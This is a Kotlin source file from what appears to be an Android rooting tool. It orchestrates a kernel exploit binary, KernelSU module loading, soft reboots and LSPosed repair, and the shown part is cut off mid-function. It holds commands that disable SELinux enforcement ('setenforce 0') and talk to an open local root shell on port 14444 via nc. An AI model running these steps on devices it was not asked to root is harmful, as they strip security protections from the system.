package com.sunday.hanroot

import android.content.Context
import android.util.Base64
import android.util.Log
import rikka.shizuku.Shizuku
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader
import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * RootEngine — 通过 Shizuku (adb shell, uid 2000) 执行 native 工具，完成整套提权+加载流程。
 *
 * 关键事实（来自本项目实测）：
 *  - 提权 exploit 必须在 adb shell / Shizuku 的 uid 2000 上下文运行：
 *    App 沙箱内 io_uring_setup 被 seccomp 拦截，且读不到 /proc/slabinfo。
 *  - ko 的加载/符号重定位都在拿到 root 之后进行。
 *  - 流程：等待负载回落 -> pwn_stage 提权 -> dump kallsyms -> ko_patch -> insmod -> 授权。
 */
object RootEngine {

    private const val TAG = "RootEngine"
    private const val DEV = "/data/local/tmp"

    /**
     * 日志汇聚：由 MainActivity 注入 appendLog，把所有底层命令执行细节写进日志页，
     * 方便测试新功能时一键抓取完整信息。为 null 时不记录。
     */
    var logSink: ((String) -> Unit)? = null
    private fun logExec(cmd: String, r: ExecResult, channel: String = "shizuku") {
        if (logSink == null) return
        val out = (r.stdout + if (r.stderr.isNotBlank()) "\n[stderr] " + r.stderr else "").trim()
        val clipped = if (out.length > 800) out.take(800) + " …(已截断 ${out.length} 字符)" else out
        runCatching {
            logSink?.invoke("CMD[$channel] exit=${r.exitCode} $cmd" +
                if (clipped.isNotEmpty()) "  → $clipped" else "")
        }
    }

    // assets/bin 下的二进制会被 releaseAssets() 放到 /data/local/tmp 并 chmod 755
    private const val PWN = "$DEV/pwn_stage"
    private const val PWN_180 = "$DEV/pwn_stage_180"
    private const val VERMAGIC_194 = "5.15.194-android13-8-gd1cdcc28f0f7 SMP preempt mod_unload modversions aarch64"
    private const val VERMAGIC_180 = "5.15.180-android13-8-g1c54d617912d SMP preempt mod_unload modversions aarch64"
    private const val PAYLOAD = "$DEV/root_payload"
    private const val KO_PATCH = "$DEV/ko_patch"
    private const val KSU_KO = "$DEV/ksu-magic5-35257-uapi6.ko"
    // AMM-AN00 (gef70c8ac1ab0, 5.15.194) 用单独编译的 ksu-amm-gef70c8a.ko：
    // 标准 GKI 布局 tasks=0x4d0 / cred=0x798；内置 ksu-magic5 是 gd1cdcc/5.15.180 ABI (cred=0x750)，
    // 在 AMM 上加载会在 setup_ksu_cred 触发内核 Oops、停在 Loading。
    private const val KSU_FINAL = "$DEV/ksu_final.ko"
    private const val KS = "$DEV/ks_live.txt"
    /** rescue-party-observer 的异常启动计数；软重启前删掉可避免软重启被抬成完整重启。 */
    private const val WATCHDOG_MITIGATION = "/metadata/watchdog/mitigation_count.txt"
    /** 删除失败时使用固定文案，UI 据此弹出 Root 授权引导。 */
    const val WATCHDOG_NEED_ROOT = "看门狗计数删除失败：请先在管理器给 HAN Root 授权 Root"

    /** 设备是否满足 Shizuku 执行条件 */
    fun shizukuAvailable(): Boolean = try {
        Shizuku.pingBinder() && Shizuku.checkSelfPermission() == android.content.pm.PackageManager.PERMISSION_GRANTED
    } catch (e: Throwable) {
        Log.w(TAG, "shizuku not available", e)
        false
    }

    /**
     * 本次开机的唯一标识。完整重启会变化，软重启（userspace reboot）保持不变。
     * 用它判断 root/LSPosed 完成态是否仍属于同一次开机，避免仅靠 uptime/elapsedRealtime
     * 在完整重启后再次满足阈值而误报“已 Root”。
     */
    fun bootId(): String? = runCatching {
        File("/proc/sys/kernel/random/boot_id").readText().trim().ifEmpty { null }
    }.getOrDefault(null)

    /** 检查当前是否已取得 root；优先 14444 root shell，其次 Shizuku，最后 App 直接 su */
    fun isRooted(): Boolean {
        val viaSocket = runCatching {
            execRootSocket("id", 5_000).stdout.contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaSocket) return true
        val viaShizuku = runCatching {
            val r = exec("su -c id", timeoutMs = 8_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaShizuku) return true
        return runCatching {
            val r = execLocalRoot("id", 12_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
    }

    /**
     * 关机 / 重启。
     * 【坑】旧实现只用 Shizuku 的 uid 2000 shell 执行 `reboot`，部分机型 shell 没有
     * CAP_SYS_BOOT 或 setprop sys.powerctl 被 SELinux 拒绝，命令失败但 Result 被吞掉，
     * 用户看到的就是「点确认没反应」。现在优先走 root(su)，逐级回退到普通 shell。
     * 命令一旦生效设备立刻重启/关机、进程会被断开，因此「无明确权限错误」即视为已下发。
     */
    fun powerOff(): Result<Unit> = runCatching { issuePower("-p", "shutdown") }

    /** 完整重启，会丢失临时 Root */
    fun restart(): Result<Unit> = runCatching { issuePower("", "reboot") }

    /**
     * 检测软重启前 WiFi 是否就绪（开关开 + 驱动 ok），只读不改系统。
     * 【坑 2026-12-23】真机实测规律：软重启前 WiFi 关着 / 未连接（driver=unloaded、
     * cnss/mhi 已 shutdown）→ 软重启只重启 userspace、内核状态机停在半 teardown，
     * 之后重开 WiFi 会 -110 超时死锁，需完整重启恢复；反之 WiFi 就绪 → 软重启后正常。
     * 本函数只返回检测结果供 UI 弹窗提示，【绝不】阻止重启、也绝不 svc wifi enable：
     * 用户执意继续时不阻拦。检测失败时返回 true（不拦），交由 UI 决定是否提示。
     */
    fun isWifiSafeBeforeSoftRestart(): Boolean {
        val script = """
            echo WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
            echo WIFI_DRV=${'$'}(getprop wlan.driver.status 2>/dev/null)
        """.trimIndent()
        val r = runCatching { execSu(script, 8_000) }.getOrNull() ?: return true
        val out = (r.stdout + r.stderr).trim()
        logSink?.invoke("WIFI_BEFORE_RESTART: $out")
        // 只有真正读到两项检测结果才算有效判定；su 不可用 / 脚本没跑起来（如 exit=127
        // su: inaccessible or not found）时按「无法判断」放行，绝不误弹「WiFi 未开启」。
        // 此时真正的软重启会因无 su 通道失败并给出 Root 授权引导，才是正确的提示。
        if (!out.contains("WIFI_ON=") || !out.contains("WIFI_DRV=")) return true
        return out.contains("WIFI_ON=1") && out.contains("WIFI_DRV=ok")
    }

    /**
     * 软重启（userspace reboot）：保留临时 Root，走真机验证过的 ksud soft-reboot 路径。
     * 不能只依赖 Shizuku 的 su：关闭 Shell 授权后 Shizuku su 会失败，但 14444 root socket
     * 仍然可用（SukiSU Nova 自己的软重启也是直接走 root，不经过 Shell）。
     */
    fun softReboot(prestartLsp: Boolean = false): Result<Unit> = runCatching {
        // 【坑 2026-12-20】ksud 必须在 ksu 的 su context 下执行，不能用 14444 socket。
        // socket 是 u:r:ueventd:s0，ksud 在其中会静默失败；而 execRootSocket 把退出码
        // 恒写成 0，于是日志显示 "CMD[socket]:14444 exit=0 ksud soft-reboot" 看似成功，
        // 设备却纹丝不动 —— 用户连点 3 次没反应就是这么来的。
        // 改用 execSu（本地 su 优先 → Shizuku su 回退）。
        val ksud = "/data/adb/ksu/bin/ksud"

        // 先确认 su 通道真的能拿到 root，避免把"su 不可用"误判成软重启成功。
        // 这一步必须成功，否则明确失败并引导用户授权，而不是静默假成功。
        val probe = runCatching { execSu("id", 8_000) }.getOrNull()
            ?: throw IllegalStateException("无可用 Root 通道：请先在管理器给 HAN Root 授权 Root")
        val probeText = probe.stdout + probe.stderr
        if (!probeText.contains("uid=0(root)")) {
            throw IllegalStateException("无可用 Root 通道：请先在管理器给 HAN Root 授权 Root")
        }

        // 软重启前清掉 rescue-party 的持久计数，避免 system_server 看到启动未完成
        // 后写入 sys.powerctl=reboot,RescueParty，把软重启变成完整重启（临时 Root 丢失）。
        // 删除失败必须阻止软重启，否则临时 Root 会被完整重启清掉。
        clearWatchdog().getOrThrow()
        logSink?.invoke("WATCHDOG_CLEARED_BEFORE_SOFT_REBOOT")

        ensureNetworkPermissive()
        logSink?.invoke("AUTO_NETWORK_BEFORE_SOFT_REBOOT")

        if (prestartLsp) {
            // 【2026-12-24 根因】ksud soft-reboot 在 services 阶段会打 `services already started,
            // skipping` 跳过模块 service.sh；而 emulated-soft-reboot.sh 的 `lspctl stop
            // --emulated-soft-reboot` 已把旧 lspd 停掉并退出，/data/adb/lspd/monitor 残留其
            // bridge socket 名。新 system_server specialize 时去读 monitor 连旧 socket 得到
            // ECONNREFUSED，重试约 12s 后永久放弃（lspbridge-cd77e4a8 实例 236 次重试日志实证）。
            // App 进程在软重启 stop 阶段也会被杀死，所以必须由脱离 App 生命周期的独立 root
            // 脚本在软重启期间提前拉起唯一的新 lspd：在 emulated-soft-reboot.sh 执行完之后、
            // system_server specialize 之前（boot_completed 清 0 后约 1.4s）拉起新 daemon，
            // 让它先写 monitor 并监听 bridge，注入桩首轮/重试窗口内即可连上。
            val scriptB64 = Base64.encodeToString(
                LSP_PRESTART_SCRIPT.toByteArray(Charsets.UTF_8),
                Base64.NO_WRAP
            )
            val writeR = runCatching {
                execSu(
                    "echo '$scriptB64' | base64 -d > /data/local/tmp/han_lsp_prestart.sh && " +
                            "chmod 755 /data/local/tmp/han_lsp_prestart.sh && echo PRESTART_WRITTEN",
                    10_000
                )
            }.getOrNull()
            if (writeR != null && (writeR.stdout + writeR.stderr).contains("PRESTART_WRITTEN")) {
                // 先启动「只负责盯新 zygote 并拉 daemon」的看护脚本（经 su -c，继承正确的
                // ksu context 与 mount namespace）；ksud soft-reboot 仍由 App 的 execSu
                // 直接下发 —— 17:40 实测把 soft-reboot 放进 14444 的 mount ns 里跑会导致
                // post-fs-data 后 boot_completed 一直为 0，最终拖成完整重启丢临时 Root。
                runCatching {
                    execSu(
                        "setsid sh /data/local/tmp/han_lsp_prestart.sh " +
                                "</dev/null >/data/local/tmp/han_lsp_prestart.out 2>&1 &",
                        8_000
                    )
                }
                logSink?.invoke("LSP_PRESTART_WATCHER_LAUNCHED")
                Thread.sleep(300)
                // 不 return，继续走下方正常 softReboot 下发逻辑（同 su context / mount ns）
            } else {
                logSink?.invoke("LSP_PRESTART_SCRIPT_WRITE_FAILED_FALLBACK_NORMAL_SR")
            }
        }

        // 下发软重启。命令一旦生效会立刻掐断 shell —— 此时 execSu 抛错属正常，
        // 视为已下发；返回但输出里没有明确拒绝字样，同样视为已下发。
        val su = runCatching { execSu("$ksud soft-reboot", 10_000) }.getOrNull()
        if (su == null) return@runCatching Unit
        val text = (su.stdout + su.stderr).trim()
        if (!execDenied(su) && !text.contains("No such file", ignoreCase = true) &&
            !text.contains("not found", ignoreCase = true) &&
            !text.contains("inaccessible", ignoreCase = true)) {
            return@runCatching Unit
        }

        throw IllegalStateException(text.ifBlank { "未找到 ksud，无法软重启" })
    }

    /**
     * 自动校准网络（对齐 TimerRoot：保持 Permissive，从源头避免断网，不加任何开关量判断）。
     * 内置 ko 已在编译期移除 late-load 的 setenforce(true)，正常已保持 Permissive；
     * 软重启重跑 post-fs-data 可能把 SELinux 拉回 Enforcing，导致 netd 的 unlabeled 包被拒、
     * WiFi「能连上但没网」。此处兜底 setenforce 0 + 温和重连，全程静默、只写日志，
     * 不弹窗、不拦用户、不读 wifi_on / driver 开关量。在 Root 成功后、软重启后自动调用。
     * 【严禁】绝不切飞行模式、绝不 svc wifi enable/disable、绝不 stop wpa_supplicant ——
     * 真机实测这些操作会把 WifiController 打进 CMD_STA_START_FAILURE / cmd wifi status 一直
     * disabled，WiFi 彻底打不开（历史第十五轮及 2026-12-23 实测）。
     */
    fun ensureNetworkPermissive() {
        val script = """
            BEFORE=${'$'}(getenforce 2>/dev/null)
            if [ "${'$'}BEFORE" != "Permissive" ]; then
                setenforce 0 2>/dev/null
                cmd wifi reconnect >/dev/null 2>&1
            fi
            echo ENFORCE=${'$'}(getenforce 2>/dev/null)
            echo NETWORK_ALIGNED
        """.trimIndent()
        val r = runCatching { execSu(script, 12_000) }.getOrNull() ?: return
        val out = (r.stdout + r.stderr).trim()
        logSink?.invoke("AUTO_NETWORK: $out")
    }

    /** 电源命令即使 exit=0，也可能在 stdout 里打印 Failed to set property；必须识别为失败。 */
    private fun powerFailed(r: ExecResult): Boolean {
        val text = r.stdout + r.stderr
        return execDenied(r) || text.contains("Failed to set property", ignoreCase = true) ||
                text.contains("failed to set", ignoreCase = true) ||
                text.contains("operation not permitted", ignoreCase = true)
    }

    private fun issuePower(flag: String, powerctl: String) {
        val rebootCmd = "reboot$flag".trim()
        var lastError = ""

        val commands = listOf(
            "/system/bin/setprop sys.powerctl $powerctl",
            "/system/bin/$rebootCmd"
        )

        // Root 后优先本地 KernelSU su；14444 socket 的 ueventd context 可能无权写 sys.powerctl。
        for (cmd in commands) {
            val r = runCatching { execSu(cmd, 10_000) }.getOrNull() ?: continue
            val text = (r.stdout + r.stderr).trim()
            if (!powerFailed(r)) return
            lastError = text
        }

        // 本地 su 失败再尝试 14444 socket / shizuku su 组合通道。
        for (cmd in commands) {
            val r = runCatching { execRoot(cmd, 10_000) }.getOrNull() ?: continue
            val text = (r.stdout + r.stderr).trim()
            if (!powerFailed(r)) return
            lastError = text
        }

        // 最后用普通 shell 兜底
        val shellCandidates = listOf(
            "setprop sys.powerctl $powerctl",
            rebootCmd
        )
        for (cmd in shellCandidates) {
            val r = runCatching { exec(cmd, 10_000) }.getOrNull() ?: continue
            val text = (r.stdout + r.stderr).trim()
            if (!powerFailed(r)) return
            lastError = text
        }
        throw IllegalStateException(lastError.ifBlank { "所有重启方式均失败" })
    }

    /**
     * 已 Root 时直接通过 root 通道拉起指定包名的 Launcher Activity。
     * 用于绕过 Android 11+ 包可见性限制（getLaunchIntentForPackage 返回 null）。
     */
    fun launchAppAsRoot(pkg: String): Boolean {
        val resolve = runCatching {
            execRoot("cmd package resolve-activity --brief $pkg", timeoutMs = 8_000)
        }.getOrNull()
        val component = ((resolve?.stdout ?: "") + (resolve?.stderr ?: ""))
            .lines()
            .map { it.trim() }
            .lastOrNull { it.contains("/") && !it.startsWith("priority=") }
        if (!component.isNullOrBlank()) {
            val r = runCatching {
                execRoot("cmd activity start-activity --user 0 -n $component", timeoutMs = 10_000)
            }.getOrNull()
            if (r != null && !execDenied(r)) return true
        }
        // 兜底：monkey 直接按包名启动
        val monkey = runCatching {
            execRoot("monkey -p $pkg -c android.intent.category.LAUNCHER 1", timeoutMs = 10_000)
        }.getOrNull() ?: return false
        val out = monkey.stdout + monkey.stderr
        return !execDenied(monkey) &&
            !out.contains("No activities found", ignoreCase = true) &&
            !out.contains("monkey aborted", ignoreCase = true)
    }

    /**
     * 执行需要 ksu su context 的命令（ksud / znctl / lspctl / daemon / zygote）。
     * Root 后优先使用 KernelSU 给 HAN Root 本体的本地 su，不再依赖 Shizuku；
     * 本地 su 不可用时才回退 Shizuku（用于提权前/尚未给 HAN Root 授权的过渡场景）。
     */
    private fun execSu(cmd: String, timeoutMs: Int = 8_000): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val local = runCatching { execLocalRoot(cmd, timeoutMs) }.getOrNull()
        if (local != null && !execDenied(local)) return local
        val viaShizuku = runCatching { exec("su -c '$quoted'", timeoutMs) }.getOrNull()
        if (viaShizuku != null && !execDenied(viaShizuku) &&
            (viaShizuku.stdout + viaShizuku.stderr).isNotBlank()) return viaShizuku
        if (viaShizuku != null && !execDenied(viaShizuku)) return viaShizuku
        return local ?: viaShizuku ?: throw IllegalStateException("无可用 Root 通道")
    }

    /** 只走本地 KernelSU su，绝不回退 Shizuku。用于 zygote/system_server 重启窗口内的命令：
     *  这类命令会打断 framework，回退到 Shizuku 远程进程会在 waitFor() 上永久卡死。 */
    private fun execLocalSuOnly(cmd: String, timeoutMs: Int = 8_000): ExecResult =
        execLocalRoot(cmd, timeoutMs)

    /** 检测 LSPosed 是否已成功运行（lspd 在线且 system_server 已注入）。
     *  必须以 lspctl 的 `System server: connected` 为准：socket 的 ueventd context 跑不了
     *  lspctl（报 "Android runtime environment is unavailable; use su instead of tsu"），
     *  因此这里走 su 通道；Shizuku 未授权时返回 false，由 UI 提示先授权 Shizuku。 */
    fun lsposedActive(): Boolean = runCatching {
        val cmd = """
            LSPCTL=""
            for p in /data/adb/ksu/bin/lspctl /data/adb/modules/zygisk_lsposed/bin/lspctl; do
              [ -x "${'$'}p" ] && LSPCTL="${'$'}p" && break
            done
            [ -z "${'$'}LSPCTL" ] && LSPCTL="lspctl"
            "${'$'}LSPCTL" status 2>/dev/null
        """.trimIndent()
        val r = execSu(cmd, timeoutMs = 8_000)
        (r.stdout + r.stderr).contains("System server: connected", ignoreCase = true)
    }.getOrDefault(false)

    enum class SuState { OK, NO_ROOT, DENIED, UNKNOWN }

    /** 不依赖 root 判断临时 KernelSU 模块是否仍加载（关闭 Shell 授权后 su 会隐藏，但模块还在） */
    fun isKernelRootLoaded(): Boolean = runCatching {
        val modules = File("/proc/modules").let { if (it.canRead()) it.readText() else "" }
        modules.contains("kernelsu", ignoreCase = true) ||
            File("/sys/module/kernelsu").exists()
    }.getOrDefault(false)

    /**
     * 区分 Shizuku 的 su 失败原因：
     * - NO_ROOT：su 不可用，且内核里确实没有临时 Root 模块；
     * - DENIED：su 不可用，但 KernelSU 模块仍在（Shell 授权被关闭时 su 会报 inaccessible/not found）；
     * - UNKNOWN：其他错误。
     */
    fun shellSuState(): SuState {
        // Root 后优先检测 HAN Root 自己的本地 KernelSU su，不再要求 Shizuku。
        val local = runCatching { execLocalRoot("id", 8_000) }.getOrNull()
        val localOut = local?.let { (it.stdout + it.stderr).trim() }.orEmpty()
        if (local != null && local.exitCode == 0 && localOut.contains("uid=0(root)")) {
            return SuState.OK
        }
        val r = runCatching { exec("su -c id", timeoutMs = 8_000) }.getOrNull() ?: return SuState.UNKNOWN
        val out = (r.stdout + r.stderr).trim()
        if (r.exitCode == 0 && out.contains("uid=0(root)")) return SuState.OK
        val lower = (localOut + "\n" + out).lowercase()
        return when {
            lower.contains("inaccessible") || lower.contains("not found") ||
                lower.contains("no such file") ->
                if (isKernelRootLoaded()) SuState.DENIED else SuState.NO_ROOT
            lower.contains("denied") || lower.contains("not allowed") ||
                lower.contains("rejected") || lower.contains("permission") -> SuState.DENIED
            else -> if (isKernelRootLoaded()) SuState.DENIED else SuState.UNKNOWN
        }
    }

    /**
     * 直接读 KernelSU allowlist 判断 Shell（uid 2000 / com.android.shell）是否已获 root 授权。
     * 【2026-12-24 实测】magic mount 的 su 是内核 execve 时按进程动态投影的，对 App/Shizuku
     * 常驻进程不稳：同一台机 16:49 本地 su 通、17:00 入口 su -c id 却失败，导致明明已给
     * Shell 授权仍弹「请给 Shell 授权」。授权名单才是权威依据，不受投影时机抖动影响。
     * allowlist 结构（头部 12 字节 "USK" + 版本 + 标志 + 条目数；每条 0x310 字节）：
     *   0x000 包名(128B)、0x100 uid(u32 LE)、0x104 allow_su(u8, 1=已授权)、0x2bc context。
     * 走 printf | nc 127.0.0.1 14444（经 Shizuku exec，与 [3/7]~[7/7] 同一条已验证通道）读取，
     * 不用 execRootSocket 直连：14444 是持久 shell 不主动关闭输出流，Java Socket 的
     * readText() 会阻塞超时。log=false 避免 base64 刷进运行日志；全程不依赖 su。
     */
    private fun isPkgRootAuthorized(pkgName: String): Boolean = runCatching {
        val script = "printf '%s\\n' 'base64 -w0 /data/adb/ksu/.allowlist' | nc 127.0.0.1 14444"
        val b64 = exec(script, 8_000, log = false).stdout.trim()
        if (b64.isEmpty()) return@runCatching false
        val data = Base64.decode(b64, Base64.DEFAULT)
        if (data.size < 12 || data[0] != 'U'.code.toByte() ||
            data[1] != 'S'.code.toByte() || data[2] != 'K'.code.toByte()) {
            return@runCatching false
        }
        val recSize = 0x310
        // 文件尾可能不足整条记录（实测 4 条但末尾少 4 字节），上限必须向上取整，
        // 否则整除会把最后一条 com.android.shell 截掉；循环内有越界保护。
        val maxRecords = (data.size - 12 + recSize - 1) / recSize
        val count = minOf(
            ByteBuffer.wrap(data, 8, 4).order(ByteOrder.LITTLE_ENDIAN).int,
            maxRecords
        )
        for (i in 0 until count) {
            val off = 12 + i * recSize
            if (off + 0x108 > data.size) break
            var end = off
            while (end < off + 128 && data[end].toInt() != 0) end++
            val pkg = String(data, off, end - off, Charsets.UTF_8)
            val allowSu = data[off + 0x104].toInt() and 0xff
            if (pkg == pkgName && allowSu != 0) return@runCatching true
        }
        false
    }.getOrDefault(false)

    fun isShellRootAuthorized(): Boolean = isPkgRootAuthorized("com.android.shell")

    fun isSelfRootAuthorized(): Boolean = isPkgRootAuthorized("com.sunday.hanroot")

    /** 修复 LSPosed / 软重启前检测：本地 HAN Root su 可用、或 HAN Root 已在 allowlist 授权、或 Shell su 兜底。 */
    fun isRootedViaSu(): Boolean =
        isSelfRootAuthorized() || shellSuState() == SuState.OK || isShellRootAuthorized()

    private val LSP_PRESTART_SCRIPT: String = """#!/system/bin/sh
DAEMON=/data/adb/modules/zygisk_lsposed/daemon
TRACE=/data/local/tmp/lsp_prestart_trace.log
OLD_ZP=${'$'}(pidof zygote64)
echo "T0 ${'$'}(date '+%H:%M:%S') watcher begin old_zygote=${'$'}OLD_ZP" > "${'$'}TRACE"
# 先清掉旧 lspd 及其 wrapper，避免多 daemon 抢 monitor
for p in ${'$'}(ps -A -o PID,ARGS | awk '/zygisk_lsposed\/daemon --force/ && !/awk/ {print ${'$'}1}'); do kill -9 ${'$'}p 2>/dev/null; done
for p in ${'$'}(pidof lspd); do kill -9 ${'$'}p 2>/dev/null; done
# 等 soft-reboot 真正开始（boot_completed 清 0），再等新 zygote64 出现
i=0
while [ ${'$'}i -lt 80 ]; do
  [ "${'$'}(getprop sys.boot_completed)" = "0" ] && break
  sleep 0.1
  i=${'$'}((i+1))
done
echo "BC0 ${'$'}(date '+%H:%M:%S') boot_completed=0" >> "${'$'}TRACE"
j=0
while [ ${'$'}j -lt 300 ]; do
  NZ=${'$'}(pidof zygote64)
  if [ -n "${'$'}NZ" ] && [ "${'$'}NZ" != "${'$'}OLD_ZP" ]; then break; fi
  sleep 0.1
  j=${'$'}((j+1))
done
echo "NEW_ZYGOTE ${'$'}(date '+%H:%M:%S.%N') pid=${'$'}(pidof zygote64) old=${'$'}OLD_ZP" >> "${'$'}TRACE"
# 此刻 emulated-soft-reboot.sh 早已执行完、post-fs-data/start 已进行；
# system_server 注入桩还有约 12s 连接重试窗口，此时拉 daemon（约 3s 建 bridge）刚好赶上。
setsid "${'$'}DAEMON" --force </dev/null >/data/local/tmp/han_lspd.log 2>&1 &
echo "DAEMON_LAUNCHED ${'$'}(date '+%H:%M:%S')" >> "${'$'}TRACE"
k=0
while [ ${'$'}k -lt 20 ]; do
  sleep 2
  echo "poll k=${'$'}k bc=${'$'}(getprop sys.boot_completed) mon=${'$'}(cat /data/adb/lspd/monitor 2>/dev/null)" >> "${'$'}TRACE"
  k=${'$'}((k+1))
done
"""

    /**
     * 修复临时 Root 下 LSPosed 未生效。
     *
     * 完整成功路径（2026-12-19 08:49 真机逐步坐实）：
     * - 关闭内置 Zygisk(NyaZygisk)，改由独立 ZygiskNext(zygisksu) 接管注入。
     * - 若注入链坏（znctl 报 Last injection failed / failed to connect / inject_state≠1），
     *   先 `ksud soft-reboot` 重建 → znctl 恢复 zygote_states:2 / inject_state:1。
     * - 手动拉起 LSPosed daemon（走 Shizuku su，不能用 14444 socket）：
     *   `setsid /data/adb/modules/zygisk_lsposed/daemon --force` → lspctl 可读但 not connected。
     * - `setprop ctl.restart zygote` 软重启 zygote → System server: connected，ko 不丢、Root 保留。
     *
     * 致命教训（2026-12-18~19 真机验证）：
     * - 【必须】先关内置 Zygisk。内置 NyaZygisk enabled 时，手动 lspd 与 zygote 重启
     *   都会触发完整内核 panic（sys.resettype=abnormal:AP_S_PANIC、ro.boot.init_fatal_panic=true），
     *   临时 ko 随之丢失。关掉内置、只用独立 zygisksu 后，soft-reboot 与 zygote 重启均不丢 Root。
     * - 绝不执行 `ksud zygisk on`（那会重新打开内置 Zygisk，回到 panic 路径）。
     * - daemon 与 zygote 重启命令必须走 Shizuku su 通道：execRoot 的 14444 socket 在后台
     *   setsid / framework 重启时会因输出流继承或连接断开而失败。
     * - daemon wrapper 会 segfault 但 lspd 能起；以 `lspctl status` 能读出版本为准，
     *   注入成功以 `System server: connected` 为准。
     *
     * 返回状态前缀：OK / NEED_SOFT_REBOOT（Zygisk 未注入，需先软重启） / NEED_REBOOT（注入未恢复）
     */
    /** ZygiskNext 是否已注入当前 zygote；未注入时不允许直接执行 LSPosed 修复。 */
    private fun isZygiskInjected(status: String): Boolean =
        status.contains("inject_state:1", ignoreCase = true) &&
                !status.contains("zygote_states:0", ignoreCase = true) &&
                !status.contains("Last injection failed", ignoreCase = true) &&
                !status.contains("User requested to exit", ignoreCase = true) &&
                !status.contains("failed to connect", ignoreCase = true) &&
                !status.contains("not running", ignoreCase = true)

    fun fixLsposed(): Result<String> = runCatching {
        val KSUD = "/data/adb/ksu/bin/ksud"
        val LSPCTL = "/data/adb/ksu/bin/lspctl"
        val DAEMON = "/data/adb/modules/zygisk_lsposed/daemon"

        // 0) 先实测 su 通道本身能拿到 uid=0，再区分「通道坏」与「文件缺失」。
        //    【2026-12-25 MAG-AN00 实测】su 未通时 execSu 返回 127 / inaccessible or not found，
        //    旧逻辑看不到 HAS_KSUD 就误报「未找到 ksud」。错误文案带「Root 通道 / 授权」，
        //    让 MainActivity 弹「给 HAN Root 授权」引导，而不是笼统的「修复失败」Toast。
        val probe = runCatching { execSu("id", timeoutMs = 8_000) }.getOrNull()
        val probeText = probe?.let { it.stdout + it.stderr }.orEmpty()
        if (probe == null || !probeText.contains("uid=0")) {
            throw IllegalStateException("Root 通道不可用（su 未返回 uid=0），请在管理器给 HAN Root 授权后重试")
        }

        // 0) 再清看门狗计数，避免后续软重启被 rescue-party 抬成完整重启；删不掉就中止修复。
        clearWatchdog().getOrThrow()
        logSink?.invoke("WATCHDOG_CLEARED_BEFORE_LSP_FIX")

        // 0) 基础校验：ksud 与 LSPosed daemon 必须在（全部走 su，socket 的 ueventd context 跑不了这些）
        //    exit 126/127 或被 execDenied 判定为通道拒绝时按 Root 通道报错，只有命令真执行了才判文件缺失。
        val kchk = execSu("[ -x $KSUD ] && echo HAS_KSUD || echo NO_KSUD", timeoutMs = 8_000)
        if (kchk.exitCode == 126 || kchk.exitCode == 127 || execDenied(kchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${kchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        if (!(kchk.stdout + kchk.stderr).contains("HAS_KSUD")) {
            throw IllegalStateException("未找到 ksud（$KSUD 不存在或不可执行）")
        }
        // 0) 模块完整性检查：Zygisk Next(zygisksu) 与 LSPosed(zygisk_lsposed) 都必须已安装且未禁用。
        //    【2026-12-25 误报修复】ksud 安装脚本里 `$BOOTMODE && MODDIRNAME=modules_update`：
        //    在运行中的系统里装模块时，文件先落在 /data/adb/modules_update/<id>，要等软重启/
        //    开机才合并到 /data/adb/modules/<id>。旧检查只看后者，刚装完会误报「缺少模块」。
        //    现在两处都认；若仅在 modules_update 中，返回 MODULES_PENDING 引导先软重启激活。
        val mchk = execSu(
            """Z=0; L=0; P=0
                |[ -f /data/adb/modules/zygisksu/module.prop ] && [ ! -e /data/adb/modules/zygisksu/disable ] && [ ! -e /data/adb/modules/zygisksu/remove ] && Z=1
                |[ "${'$'}Z" = 0 ] && [ -f /data/adb/modules_update/zygisksu/module.prop ] && [ ! -e /data/adb/modules_update/zygisksu/disable ] && [ ! -e /data/adb/modules_update/zygisksu/remove ] && { Z=1; P=1; }
                |[ -f /data/adb/modules/zygisk_lsposed/module.prop ] && [ ! -e /data/adb/modules/zygisk_lsposed/disable ] && [ ! -e /data/adb/modules/zygisk_lsposed/remove ] && L=1
                |[ "${'$'}L" = 0 ] && [ -f /data/adb/modules_update/zygisk_lsposed/module.prop ] && [ ! -e /data/adb/modules_update/zygisk_lsposed/disable ] && [ ! -e /data/adb/modules_update/zygisk_lsposed/remove ] && { L=1; P=1; }
                |echo Z=${'$'}Z L=${'$'}L P=${'$'}P""".trimMargin(),
            timeoutMs = 8_000
        )
        if (mchk.exitCode == 126 || mchk.exitCode == 127 || execDenied(mchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${mchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        val mm = Regex("""Z=(\d+) L=(\d+) P=(\d+)""").find(mchk.stdout + mchk.stderr)
        val hasZygisk = mm?.groupValues?.get(1) == "1"
        val hasLsposed = mm?.groupValues?.get(2) == "1"
        val modulesPending = mm?.groupValues?.get(3) == "1"
        if (!hasZygisk || !hasLsposed) {
            val missing = buildList {
                if (!hasZygisk) add("Zygisk Next（zygisksu）")
                if (!hasLsposed) add("LSPosed（zygisk_lsposed）")
            }
            throw IllegalStateException(
                "MISSING_MODULES:未安装或未启用：${missing.joinToString("、")}。" +
                    "请先在 KernelSU / SukiSU 管理器中安装并启用这些模块，再点「修复 LSPosed」。"
            )
        }
        if (modulesPending) {
            // 模块已安装但还在 modules_update 暂存区：此刻还无法注入/拉 daemon，
            // 明确提示软重启激活，而不是误报「缺少模块」。
            throw IllegalStateException("MODULES_PENDING:模块已安装，尚未生效，需要软重启激活")
        }
        val dchk = execSu(
            "[ -x $DAEMON ] && echo HAS_LSP || echo NO_LSP", timeoutMs = 8_000
        )
        if (dchk.exitCode == 126 || dchk.exitCode == 127 || execDenied(dchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${dchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        if (!(dchk.stdout + dchk.stderr).contains("HAS_LSP")) {
            throw IllegalStateException(
                "MISSING_MODULES:LSPosed 模块文件不完整（缺少 daemon），请在管理器重新安装 LSPosed 模块。"
            )
        }

        // 1) 若已注入直接返回成功
        val before = execSu(
            "L=$LSPCTL; [ -x \"${'$'}L\" ] || L=/data/adb/modules/zygisk_lsposed/lspctl; \"${'$'}L\" status 2>&1",
